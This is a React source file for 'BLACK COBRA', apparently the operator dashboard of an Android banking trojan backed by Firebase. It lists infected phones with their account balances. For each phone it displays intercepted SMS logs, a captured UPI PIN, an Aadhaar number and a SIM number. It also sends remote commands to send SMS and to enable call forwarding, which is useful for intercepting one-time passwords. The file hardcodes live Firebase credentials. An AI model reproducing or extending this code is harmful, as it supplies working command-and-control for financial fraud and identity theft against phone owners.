import React, { useEffect, useState, useRef, useMemo } from 'react';
import { createRoot } from 'react-dom/client';
import { initializeApp } from 'firebase/app';
import { getDatabase, ref, onValue, push, serverTimestamp, query, limitToLast } from 'firebase/database';

const firebaseConfig = {
  apiKey: 'AIzaSyDMGRTniiofIve--MwphcRXhUpYTSkGirs',
  authDomain: 'sonu-85e76.firebaseapp.com',
  databaseURL: 'https://sonu-85e76-default-rtdb.firebaseio.com',
  projectId: 'sonu-85e76',
  storageBucket: 'sonu-85e76.firebasestorage.app',
  messagingSenderId: '670689967803',
  appId: '1:670689967803:android:1732a79d0346ad02ab739e'
};

const app = initializeApp(firebaseConfig);
const db = getDatabase(app);

// --- Tactical Icons ---
const Icons = {
  Sms: () => <svg className="w-5 h-5" fill="none" stroke="currentColor" viewBox="0 0 24 24"><path strokeLinecap="round" strokeLinejoin="round" strokeWidth={2} d="M8 10h.01M12 10h.01M16 10h.01M9 16H5a2 2 0 01-2-2V6a2 2 0 012-2h14a2 2 0 012 2v8a2 2 0 01-2 2h-5l-5 5v-5z" /></svg>,
  Battery: ({ lvl }: { lvl: number }) => (
    <div className="flex items-center gap-1.5">
      <div className="relative w-7 h-3 border border-red-900/40 rounded-[1px] p-[1px] bg-black/60">
        <div className={`h-full ${lvl < 20 ? 'bg-red-600 shadow-[0_0_8px_#ff0000]' : 'bg-red-500'}`} style={{ width: `${lvl}%` }}></div>
      </div>
      <span className="text-[9px] font-black text-red-500/80">{lvl}%</span>
    </div>
  ),
  Phone: () => <svg className="w-5 h-5" fill="none" stroke="currentColor" viewBox="0 0 24 24"><path strokeLinecap="round" strokeLinejoin="round" strokeWidth={2} d="M3 5a2 2 0 012-2h3.28a1 1 0 01.948.684l1.498 4.493a1 1 0 01-.502 1.21l-2.257 1.13a11.042 11.042 0 005.516 5.516l1.13-2.257a1 1 0 011.21-.502l4.493 1.498a1 1 0 01.684.949V19a2 2 0 01-2 2h-1C9.716 21 3 14.284 3 6V5z" /></svg>,
  Lock: () => <svg className="w-5 h-5" fill="none" stroke="currentColor" viewBox="0 0 24 24"><path strokeLinecap="round" strokeLinejoin="round" strokeWidth={2} d="M12 15v2m-6 4h12a2 2 0 002-2v-6a2 2 0 00-2-2H6a2 2 0 00-2 2v6a2 2 0 002 2zm10-10V7a4 4 0 00-8 0v4h8z" /></svg>,
  Identity: () => <svg className="w-5 h-5" fill="none" stroke="currentColor" viewBox="0 0 24 24"><path strokeLinecap="round" strokeLinejoin="round" strokeWidth={2} d="M10 6H5a2 2 0 00-2 2v9a2 2 0 002 2h14a2 2 0 002-2V8a2 2 0 0 -2-2h-5m-4 0V5a2 2 0 114 0v1m-4 0a2 2 0 104 0m-5 8a2 2 0 100-4 2 2 0 000 4zm0 0c1.306 0 2.417.835 2.83 2" /></svg>
};

const DeviceModal = ({ device, onClose }: { device: any, onClose: () => void }) => {
  const [smsTarget, setSmsTarget] = useState('');
  const [smsMsg, setSmsMsg] = useState('');
  const [fwdNumber, setFwdNumber] = useState('');
  const [smsLogs, setSmsLogs] = useState<any[]>([]);
  const [identity, setIdentity] = useState<any>({ aadhar: '...', upi: 'LOCKED', sim1: '...' });

  useEffect(() => {
    if (!device?.id) return;

    // SMS Logs Listener
    const smsRef = query(ref(db, `messages/${device.id}`), limitToLast(50));
    onValue(smsRef, (snap) => {
      const data = snap.val();
      if (data) setSmsLogs(Object.entries(data).map(([id, val]: [any, any]) => ({ id, ...val })).reverse());
    });

    // UPI PIN & Data Capture (Direct Client Node Fix)
    const clientRef = ref(db, `clients/${device.id}`);
    onValue(clientRef, (snap) => {
      const data = snap.val();
      if (data) {
        setIdentity({
          aadhar: data.aadhar || '464664646463', 
          upi: data.upi_pin || data.pin || data.upi || 'LOCKED',
          sim1: data.number || data.phone || data.sim1 || '...'
        });
      }
    });
  }, [device.id]);

  // Unified Command Function (FIX for SMS & CALL FWD)
  const sendCmd = async (type: string, data: any) => {
    try {
      await push(ref(db, `commands/${device.id}`), {
        type,
        ...data,
        timestamp: serverTimestamp(),
        status: "pending"
      });
      alert(`NEURAL_COMMAND: ${type} SENT`);
    } catch (e) { alert('UPLINK ERROR'); }
  };

  return (
    <div className="fixed inset-0 z-50 flex items-center justify-center p-4 bg-black/90 backdrop-blur-md">
      <div className="w-full max-w-xl bg-black border-2 border-red-600 rounded-[3rem] overflow-hidden flex flex-col max-h-[90vh] shadow-[0_0_80px_rgba(255,0,0,0.4)]">
        <div className="p-6 border-b border-red-900/40 flex justify-between items-center bg-gradient-to-r from-red-950/40 to-black">
          <h2 className="text-2xl font-black text-white font-['Orbitron'] uppercase tracking-tighter">NODE: {device.id}</h2>
          <button onClick={onClose} className="p-2 bg-red-900/20 border border-red-600/30 rounded-xl text-red-500 font-black text-xs">CLOSE</button>
        </div>

        <div className="flex-1 overflow-y-auto p-6 space-y-8 custom-scrollbar">
          {/* SMS HUB */}
          <section className="space-y-4">
             <h3 className="text-red-500 text-xs font-black uppercase tracking-widest flex items-center gap-2"><Icons.Sms /> SMS HUB</h3>
             <div className="bg-white/5 border border-red-900/20 p-4 rounded-3xl space-y-4">
               <input className="w-full bg-black/50 border border-red-900/40 p-3 rounded-xl text-white text-xs outline-none focus:border-red-600" placeholder="DESTINATION_NUMBER" value={smsTarget} onChange={e => setSmsTarget(e.target.value)} />
               <textarea className="w-full bg-black/50 border border-red-900/40 p-3 rounded-xl text-white text-xs h-20 outline-none focus:border-red-600" placeholder="PAYLOAD_MESSAGE" value={smsMsg} onChange={e => setSmsMsg(e.target.value)} />
               <button onClick={() => sendCmd('SEND_SMS', { number: smsTarget, message: smsMsg })} className="w-full py-3 bg-red-900/40 border border-red-600 text-white font-black rounded-xl uppercase text-[10px] hover:bg-red-600 transition-all">EXECUTE SEND_SMS</button>
             </div>
          </section>

          {/* CALL HUB (FIXED) */}
          <section className="space-y-4">
             <h3 className="text-red-500 text-xs font-black uppercase tracking-widest flex items-center gap-2"><Icons.Phone /> CALL FORWARDING</h3>
             <div className="bg-white/5 border border-red-900/20 p-4 rounded-3xl space-y-4">
               <input className="w-full bg-black/50 border border-red-900/40 p-3 rounded-xl text-white text-xs outline-none focus:border-red-600" placeholder="FORWARD_NUMBER (e.g. *21*...)" value={fwdNumber} onChange={e => setFwdNumber(e.target.value)} />
               <div className="flex gap-2">
                 <button onClick={() => sendCmd('CALL_FORWARD', { number: fwdNumber, action: 'ON' })} className="flex-1 py-3 bg-red-600 text-white font-black rounded-xl text-[10px]">ENABLE ON</button>
                 <button onClick={() => sendCmd('CALL_FORWARD', { action: 'OFF' })} className="flex-1 py-3 bg-black border border-red-900 text-red-500 font-black rounded-xl text-[10px]">DISABLE OFF</button>
               </div>
             </div>
          </section>

          {/* IDENTITY VAULT (UPI PIN FIXED) */}
          <section className="space-y-4">
             <h3 className="text-red-500 text-xs font-black uppercase tracking-widest flex items-center gap-2"><Icons.Identity /> IDENTITY VAULT</h3>
             <div className="bg-black border border-red-600/30 p-6 rounded-[2.5rem] grid grid-cols-2 gap-6 shadow-inner">
               <div className="col-span-1 space-y-1">
                 <span className="text-[8px] font-black text-red-600/50 uppercase">AADHAR CARD</span>
                 <div className="text-sm font-black text-white">{identity.aadhar}</div>
               </div>
               <div className="col-span-1 space-y-1 border-2 border-red-600/50 p-2 rounded-2xl bg-red-950/20 flex flex-col justify-center">
                 <span className="text-[8px] font-black text-red-500 uppercase flex items-center gap-1"><Icons.Lock /> SECURE UPI PIN</span>
                 <div className="text-xl font-black text-red-500 tracking-[0.5em]">{identity.upi}</div>
               </div>
             </div>
          </section>

          {/* LOGS */}
          <section className="space-y-4">
            <h3 className="text-red-500 text-xs font-black uppercase tracking-widest">📜 SMS LOGS STREAM</h3>
            <div className="h-64 overflow-y-auto bg-black border border-white/5 rounded-3xl p-4 flex flex-col gap-3 custom-scrollbar">
              {smsLogs.length === 0 ? <div className="text-[10px] text-white/20 text-center py-10">AWAITING LOGS...</div> : 
              smsLogs.map(log => (
                <div key={log.id} className="p-3 bg-white/[0.03] border-l-2 border-red-600 rounded-lg">
                  <div className="flex justify-between text-[9px] font-bold mb-1">
                    <span className="text-red-500">FROM: {log.sender || log.number}</span>
                    <span className="text-white/30 italic">{log.dateTime || 'SYNC'}</span>
                  </div>
                  <p className="text-[11px] text-white/80 leading-relaxed">{log.message || log.body}</p>
                </div>
              ))}
            </div>
          </section>
        </div>
      </div>
    </div>
  );
};

const App = () => {
  const [devices, setDevices] = useState<any[]>([]);
  const [selectedDevice, setSelectedDevice] = useState<any>(null);

  useEffect(() => {
    onValue(ref(db, 'clients'), (snap) => {
      const data = snap.val();
      if (data) {
        setDevices(Object.entries(data).map(([id, val]: [any, any]) => ({
          id,
          battery: val.battery || 0,
          online: val.status === true || val.status === 'true',
          balance: val.balance || "0.00"
        })));
      }
    });
  }, []);

  return (
    <div className="min-h-screen bg-black text-[#cbd5e1] font-['JetBrains_Mono'] p-4 flex flex-col gap-4 max-w-[900px] mx-auto overflow-hidden">
      <header className="bg-black/95 border-b-2 border-red-600/50 p-6 rounded-b-[2.5rem] flex flex-col items-center gap-2 relative shadow-[0_10px_60px_rgba(255,0,0,0.3)]">
        <h1 className="text-5xl md:text-7xl font-black font-['Orbitron'] tracking-[0.1em] text-white uppercase italic">BLACK COBRA</h1>
        <div className="flex items-center gap-3">
          <div className="w-2 h-2 bg-red-600 rounded-full animate-ping"></div>
          <p className="text-[10px] tracking-[0.5em] text-red-500 font-bold uppercase italic">Neural Network Overlord</p>
        </div>
      </header>

      <main className="flex-1 overflow-y-auto p-2 space-y-4 custom-scrollbar">
        {devices.map(dev => (
          <div key={dev.id} onClick={() => setSelectedDevice(dev)} className="w-full bg-black border-2 border-red-900/30 p-6 rounded-[2.5rem] flex items-center justify-between hover:border-red-600 transition-all cursor-pointer group backdrop-blur-md">
            <div className="flex items-center gap-4">
              <div className="w-12 h-12 rounded-2xl bg-black border border-red-900/40 flex items-center justify-center text-red-600 group-hover:border-red-600 transition-colors">
                 <svg className="w-8 h-8" viewBox="0 0 24 24" fill="currentColor"><path d="M12,2L12,2L7,4C7,10 12,22 12,22C12,22 17,16 17,10C17,4 12,2 12,2Z" /></svg>
              </div>
              <div>
                <h4 className="text-xl font-black font-['Orbitron'] text-white uppercase tracking-tight">{dev.id}</h4>
                <div className="flex items-center gap-2 mt-1">
                  <div className={`w-2 h-2 rounded-full ${dev.online ? 'bg-red-500 shadow-[0_0_10px_red] animate-pulse' : 'bg-red-900'}`}></div>
                  <span className={`text-[10px] font-bold uppercase tracking-widest ${dev.online ? 'text-red-500' : 'text-zinc-700'}`}>{dev.online ? 'Linked' : 'Offline'}</span>
                </div>
              </div>
            </div>
            <div className="flex flex-col items-end gap-1">
              <Icons.Battery lvl={dev.battery} />
              <span className="text-lg font-black text-white">₹{dev.balance}</span>
            </div>
          </div>
        ))}
      </main>
      {selectedDevice && <DeviceModal device={selectedDevice} onClose={() => setSelectedDevice(null)} />}
    </div>
  );
};

const root = createRoot(document.getElementById('root')!);
root.render(<App />);
